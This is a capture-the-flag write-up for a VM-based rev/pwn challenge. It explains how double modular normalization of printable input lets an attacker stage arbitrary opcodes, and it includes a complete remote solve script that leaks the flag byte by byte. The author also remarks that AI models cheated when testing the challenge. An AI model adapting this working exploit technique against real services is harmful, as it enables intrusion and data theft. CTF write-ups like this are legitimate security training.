# artifact-4-revenge — Rev (936 pts)

**Flag:** `grey{vm_1s_r34lly_n0+_th4t_h4rd}`

## Challenge

> Opus kept cheating when clanktesting this one LOL
> **NOTE:** In case we forgot to tag this properly: This is a rev+pwn challenge

**Remote:** `nc challs.nusgreyhats.org 31167`

**Handout:** `dist-artifact-4-revenge.zip` containing `chal.py` and `vm.bin`.

The author's warning — "Opus kept cheating when clanktesting this one" — turns out to be literal: the embedded `FLAG` in `chal.py` is a decoy (`grey{fake_flag_for_testing_abcd}`). The real flag lives only on the remote process. Any solve strategy that relies on static local analysis will recover the decoy, not the flag.

## Recon

**`chal.py`** implements a self-contained 256-byte VM:

```python
with open('vm.bin', 'rb') as f:
    MEM = list(f.read()[:0x100].ljust(0x100, b'\0'))
FLAG = os.environ.get('FLAG', 'grey{fake_flag_for_testing_abcd}')
MEM[0x90:0xB0] = list(FLAG.encode())   # flag at addresses 0x90..0xAF
r = [0 for _ in range(8)]              # r[7] = PC
```

The VM reads bytecode from `MEM`, which starts from `vm.bin`. Key registers: `r[7]` is the program counter; `r[6]` is a stack pointer (stack grows down). Instruction format: four bytes `op x y z`.

**Instruction set (the relevant subset):**

| Opcode | Semantics |
|--------|-----------|
| `F0 x y z` | `r[x] = (r[y] + z) % 256` |
| `F1 x y z` | `r[x] = MEM[(r[y] + z) % 256]` |
| `F2 x y z` | `MEM[(r[x] + y) % 256] = r[z]` |
| `F3 x` | push `r[x]` (decrement r6, store) |
| `F4 x` | pop into `r[x]` (load, increment r6) |
| `F5 x y z` | if `r[x] != r[y]`: `r[7] += z` (branch) |
| `F6 x` | read line into `MEM[r[x]..]; only printable bytes (0x20–0x7e) written; NUL-terminate |
| `F7 x` | `print(r[x]); exit()` |
| `F8 x` | push current `r[7]`; `r[7] += x` (call) |
| _other_ | print `=== ILLEGAL INSTRUCTION ===`; exit |

**vm.bin layout (reversed):**

- `pc00..03`: entry / push setup
- `pc04`: `F7 01 00 00` — print `r[1]` and exit (the success path)
- `pc08..38`: **normalizer** — subtracts `0x20` from each byte in `MEM[r3 .. r3+r4]`; terminates on NUL
- `pc48..54`: **input loop** — calls `F6` to read a line into `MEM[r5]`, then calls normalizer with `r3=r5`, `r4=0x20`
- `pc58..8c`: **compare loop** — compares normalized `MEM[r3+i]` against `MEM[0x90+i]` (the flag) byte-by-byte; mismatch zeroes `r1` via `pc80`
- `pc90..af`: flag region

**The normalization ceiling.** Because `F6` only writes printable bytes (0x20–0x7e), after one subtraction of 0x20 the byte values are in 0x00–0x5e. The real flag bytes `g`, `r`, `e`, `y`, `{`, `}` are in 0x67–0x7d, so after normalization they become 0x47–0x5d — and **the checker compares the already-stored 0x67–0x7d values at 0x90+ against the normalized 0x47–0x5d inputs, which never match**. There is no way to enter the real flag via a straight input-then-compare path. The challenge requires exploiting the VM's self-modifying property.

## Vulnerability / key insight

**Double-normalization code staging via wrap-around arithmetic.**

The VM's normalization subtracts `0x20` modulo 256. Two successive subtractions of `0x20` subtract `0x40` total. Because the subtraction wraps, a byte `b` can be encoded as the printable byte `(b + 0x40) & 0xff` so that after two rounds of `-0x20` it lands back at `b`. Crucially:

- `b = 0xF0` → encode as `0x30` (printable `'0'`). After first `-0x20`: `0x10`. After second `-0x20`: `0xF0` (wrapped). ✓
- `b = 0xF1` → `0x31`, same. ✓
- `b = 0xF7` → `0x37`. ✓
- `b = k` where `0 ≤ k ≤ 0x3e` → encode as `0x40 + k` (printable `'@'`..`'~'`). After two `-0x20`: `k`. ✓

So **any opcode in 0x00–0x3e or 0xE0–0xFF can be round-tripped through two normalizer passes** from a single printable input byte. This is sufficient for the full instruction set `F0..F7` (0xF0–0xF7 ⊂ 0xE0–0xFF) and small operands ≤ 0x3e.

The missing piece is **triggering the normalizer twice on the same region without a second `input()` call**. The exploit achieves this by:

1. **Returning to `pc48` with `r6 = 0`** — a specific saved-frame suffix in input 1 (`0x7d 0x48`) causes the mismatch epilogue to pop and return through `pc48`, issuing a second prompt while leaving `r6 = 0`.
2. **Planting a raw return byte `0x60` at `MEM[0x00]`** — input 1 places a raw `0x60` byte (backtick character, which does not go through the normalizer at that moment) at `MEM[0x00]`.
3. **Crafting line 2 so `pc5c` becomes `F0 07 06 08` after one normalization** — `r7 = r6 + 8 = 0x08`, i.e., a direct jump to the normalizer entry at `pc08` without calling (`F8`). Since no call was made, no return address is pushed onto the stack.
4. **The no-call normalizer pops `r7` from `MEM[r6]` = `MEM[0x00]` = `0x60`** — the normalizer's epilogue pops `r7` from `r6-1+1 = r6 = 0`, landing at `pc60`.
5. **`pc60..pc6b` holds double-normalized code staged by line 2** — the second normalization applies here, producing the final opcode sequence:
   - `pc60: F0 05 05 k` — `r5 += k`
   - `pc64: F1 02 05 z` — `r2 = MEM[r5 + z]` = `FLAG[j]`
   - `pc68: F7 02 00 00` — `print r2; exit`

The value `r5 = 0x7d` is left by the mismatch epilogue. Choosing $k, z$ such that $k + z = 0x90 + j - 0x7d = 0x13 + j$ (with $k, z \leq 0x3e$) leaks any flag byte at index $j \in [0, 105]$.

**General lesson:** any VM that uses modular-arithmetic normalization on controlled input is vulnerable to double-normalization code staging. If the normalizer can be called twice on the same region (via a direct jump that bypasses the call/push), and the first pass can install a jump-to-normalizer instruction, arbitrary high opcodes can be synthesized from all-printable input in two rounds.

## Exploitation

### Step 1 — Map the VM layout

Read `chal.py` and disassemble `vm.bin`. Reconstruct the instruction table and confirm the normalizer, compare, and input-read code regions.

### Step 2 — Find the mismatch frame

After the compare loop rejects input (32 `'A'` bytes), the mismatch epilogue pops saved registers from the stack. The saved frame bytes in the input control which `r5`/`r7` values are popped. Sending the trailing bytes `[0x7d, 0x48]` causes:
- `r5 = 0x7d` (restored)
- `r7 = 0x48` (PC returns to `pc48` — the start of the input-read loop)

This issues a second `>>> ` prompt. Meanwhile, the extra byte `0x60` was written raw to `MEM[0x00]` by the first input (as the 36th printable character in the stream; `F6` just keeps writing sequentially, and this byte lands at `ptr=0x00`).

### Step 3 — Construct line 2 to trigger double normalization

Line 2 is 16 printable bytes written at `MEM[0x5d..0x6c]`. The normalizer is then called on this region (subtracting 0x20 from each byte). The first three bytes are chosen so that after one normalization, `MEM[0x5c]` = `F0 07 06 08`:

| raw byte at offset | value | after 1st norm |
|--------------------|-------|----------------|
| `MEM[0x5d]` | `0x27` | `0x07` → makes the `y`-operand of the `F0` at pc5c equal `0x07` (i.e., source = r[6]) |
| `MEM[0x5e]` | `0x26` | `0x06` → `z`-operand = 0x06 |
| `MEM[0x5f]` | `0x28` | `0x08` → result: `r[7] = r[6] + 8 = 0 + 8 = 0x08` |

Executing `F0 07 06 08` with `r6 = 0` sets `r7 = 0x08` — jumping to the normalizer without a call.

### Step 4 — Stage the print stub via double normalization

The remaining 13 bytes of line 2 encode the final stub at `pc60..pc6b` using `raw = (b + 0x40) & 0xff`:

```python
# After TWO normalizations, these bytes decode to:
# pc60: F0 05 05 k   →  r5 = r5 + k   (= 0x7d + k)
# pc64: F1 02 05 z   →  r2 = MEM[r5 + z]  (= FLAG[j])
# pc68: F7 02 00 00  →  print r2; exit
```

The no-call normalizer's epilogue pops `r7` from `MEM[r6] = MEM[0x00] = 0x60`, landing at `pc60`.

### Step 5 — Leak all flag bytes remotely

For each flag index $j$:
1. Open a fresh TCP connection to `challs.nusgreyhats.org:31167`
2. Send line 1: `b'A' * 32 + bytes([0x7d, 0x48, 0x60])`
3. Wait for the second `>>> ` prompt
4. Send line 2: 16 bytes with the double-normalized stub for index $j$
5. Read the decimal number from stdout — that is `FLAG[j]`
6. Append the byte; stop when `}` is reached after a `grey{` prefix

The final `solve_remote.py`:

```python
#!/usr/bin/env python3
# Fire GPT's double-normalization byte-leak exploit at the REMOTE artifact-4 service.
# payload_for_index() inlined verbatim from GPT's solve.py (self-contained).
import socket, re, sys

def payload_for_index(j: int):
    if not 0 <= j <= 105:
        raise ValueError('payload supports flag indexes 0..105')
    line1 = b'A' * 32 + bytes([0x7d, 0x48, 0x60])
    delta = (0x90 + j) - 0x7d
    k = max(0, delta - 0x3e)
    z = delta - k
    if not (0 <= k <= 0x3e and 0 <= z <= 0x3e):
        raise ValueError(f'cannot encode index {j}')
    L = 16
    line = bytearray(b'A' * L)
    line[0:3] = bytes([0x27, 0x26, 0x28])
    def put_double_norm(addr, final_bytes):
        for n, b in enumerate(final_bytes):
            off = addr + n - 0x5d
            if not (0 <= off < L): raise ValueError('line too short')
            raw = (b + 0x40) & 0xff
            if not (0x20 <= raw < 0x7f): raise ValueError(f'byte {b:#x} not double-normalizable')
            line[off] = raw
    put_double_norm(0x60, [0xF0, 0x05, 0x05, k])
    put_double_norm(0x64, [0xF1, 0x02, 0x05, z])
    put_double_norm(0x68, [0xF7, 0x02, 0x00, 0x00])
    return line1, bytes(line)

HOST = sys.argv[1] if len(sys.argv) > 1 else 'challs.nusgreyhats.org'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31167

def recv_until(s, marker, t=10):
    s.settimeout(t); buf=b''
    try:
        while marker not in buf:
            d=s.recv(4096)
            if not d: break
            buf+=d
    except socket.timeout: pass
    return buf

def leak(j):
    l1,l2 = payload_for_index(j)
    s = socket.create_connection((HOST,PORT), timeout=15)
    recv_until(s,b'>>> '); s.sendall(l1+b'\n')
    recv_until(s,b'>>> '); s.sendall(l2+b'\n')
    s.settimeout(8); out=b''
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: pass
    s.close()
    nums = re.findall(rb'(?m)^\s*([0-9]{1,3})\s*$', out)
    if not nums: raise RuntimeError(f'no byte j={j}; tail={out[-160:]!r}')
    return int(nums[-1]), out

flag=bytearray()
for j in range(106):
    b,raw = leak(j)
    flag.append(b)
    if j < 1:
        print(f'--- RAW remote exchange (byte {j}) proving LIVE service ---\n{raw.decode("latin1")[:400]}\n---')
    print(f'[{j:02d}] {b:3d} {chr(b) if 32<=b<127 else "."}  {bytes(flag).decode("latin1","replace")!r}', flush=True)
    if b==ord('}') and bytes(flag).startswith(b'grey{'): break
print('REMOTE_FLAG:', bytes(flag).decode('latin1','replace'))
```

## Flag + lesson

`grey{vm_1s_r34lly_n0+_th4t_h4rd}`

The exploit works because the normalizer performs **modular subtraction** (`-0x20 mod 256`), not a clamped operation. Composing two rounds of `-0x20$ shifts bytes by $-0x40 \pmod{256}$, forming an invertible group action: any target byte $b$ is reachable by supplying the printable byte $(b + 0x40) \bmod 256$ — provided that pre-image is itself printable (satisfied for $b \in [0x00, 0x3e] \cup [0xE0, 0xFF]$, which covers the entire VM instruction opcode range). Combined with a no-call jump into the normalizer (bypassing the push/return mechanism) and a carefully planted raw return byte, this lets an attacker stage arbitrary high opcodes entirely from printable input. The decoy local flag is a red herring — without the remote connection, no oracle-based approach could ever output the real flag.

**Reusable lesson:** in a self-modifying VM where normalization is a modular arithmetic operation, two successive normalizer invocations on the same region act as encoding/decoding, enabling full opcode injection from printable-only input. Always assess whether the normalization is clamped (safe) or wrapping (exploitable), and whether the normalizer can be triggered more than once on the same memory window without fresh input.
